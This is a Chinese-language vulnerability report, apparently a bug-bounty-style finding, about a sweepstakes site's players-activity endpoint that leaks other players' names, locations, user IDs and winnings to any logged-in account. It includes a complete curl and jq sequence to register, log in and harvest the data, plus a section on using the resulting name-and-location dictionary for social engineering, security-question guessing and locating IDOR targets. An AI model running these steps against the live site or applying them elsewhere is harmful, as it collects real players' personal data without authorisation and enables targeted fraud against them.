# sweepico.com GET /rest/players-activity/ 登录态跨玩家 PII 泄露

## 结论
登录后的「Last winners / ActivityFeed」数据源 `/rest/players-activity/` 未按登录用户隔离、也未做字段脱敏，
一次请求返回全站多名玩家的：

| 字段 | 含义 |
|---|---|
| `login` | 数字登录名 == userId（与 registerV2 返回的 userId、getProfile.login 一致） |
| `nickname` | 昵称（带 `1685***` 式掩码） |
| `name` | 真实名（如 Kristina / Juan / Amy） |
| `surname` | 姓氏首字母（如 K / A / S） |
| `city` / `state` | 城市 / 州（如 Jackson AL、Aurora IL、Corpus Christi TX） |
| `rankLeagueSectionTitle` | 联赛段位（Rookie 等） |
| `gameMode` / `type` | SweepStakes / bigwin / win |
| `data.title` / `data.winAmount` / `data.betAmount` | 游戏名、中奖额、下注额 |

不含 email / phone，单条不足以直接接管账号；但补齐了「数字 login → userId → 真实姓名 + 所在地」映射，
可与同目标其他泄露面（Centrifugo / jackpots 的 login、活动流、排行榜）直接对齐。

## 复现（完整命令）
```bash
H='https://sweepico.com'

# 1) 自助注册（无验证码、无需邮箱验证）
curl -sk --noproxy '*' -c cj.txt -X POST "$H/api/rest/registerV2/" \
  -H 'Content-Type: application/json' \
  --data '{"contact":"<任意邮箱>","password":"<强口令>","agree":true}'
# 200 {"success":true,"userId":"<数字>"}

# 2) 登录
curl -sk --noproxy '*' -c cj.txt -b cj.txt -X POST "$H/api/rest/login/" \
  -H 'Content-Type: application/json' \
  --data '{"login":"<任意邮箱>","password":"<强口令>"}'
# 200 {"success":true}  + PHPSESSID / identity

# 3) 拉泄露面
curl -sk --noproxy '*' -b cj.txt --compressed -o pa.json \
  -w '%{http_code} %{size_download}B\n' "$H/rest/players-activity/"
jq -r '.data[] | [.login,.nickname,.name,.surname,.city,.state,.rankLeagueSectionTitle,.data.winAmount,.data.betAmount] | @tsv' pa.json | head

# 4) 阴性对照（不带 Cookie）
curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}B\n' "$H/rest/players-activity/"

# 5) 证明 login == userId
curl -sk --noproxy '*' -b cj.txt "$H/rest/getProfile"
```

## 判据
- 带会话：`200`，约 8~10 KB，`data[]` 含上表全部字段、含多名不同 `login`。
- 不带会话：`401` / `0B` → 说明是**登录态接口未脱敏**，不是公开数据。
- `getProfile.login == registerV2.userId` → login 即主键，泄露行可归属到具体账号。

## 前端旁证
`/_nuxt/CzlqHHmN.js` 中 `recentWinners` / `playersActivity` 直接消费该接口，组件名 ActivityFeed（"Last winners"），
证明泄露面就是产品功能入口，非调试残留。

## 同族端点对照（均无此问题，别误报）
- `/rest/page/referrals/`：仅返回自己
- `/rest/rank-league/*`：仅配置
- lottery 系列：200 / 0B
- `/rest/search/`：仅游戏

## 利用价值 / 边界
- 有价值：把 login 号段变成「真实姓名 + 城市州」字典，供社工、密保问题、KYC 信息交叉验证、其他按 userId 的 IDOR 接口做定位。
- 无价值的地方（别夸大）：没有 email/phone/证件号，**不能**直接推出 code=true 账号接管；
  且数据是「中奖播报」性质、量级受活动流限制，需多次/分页采样。
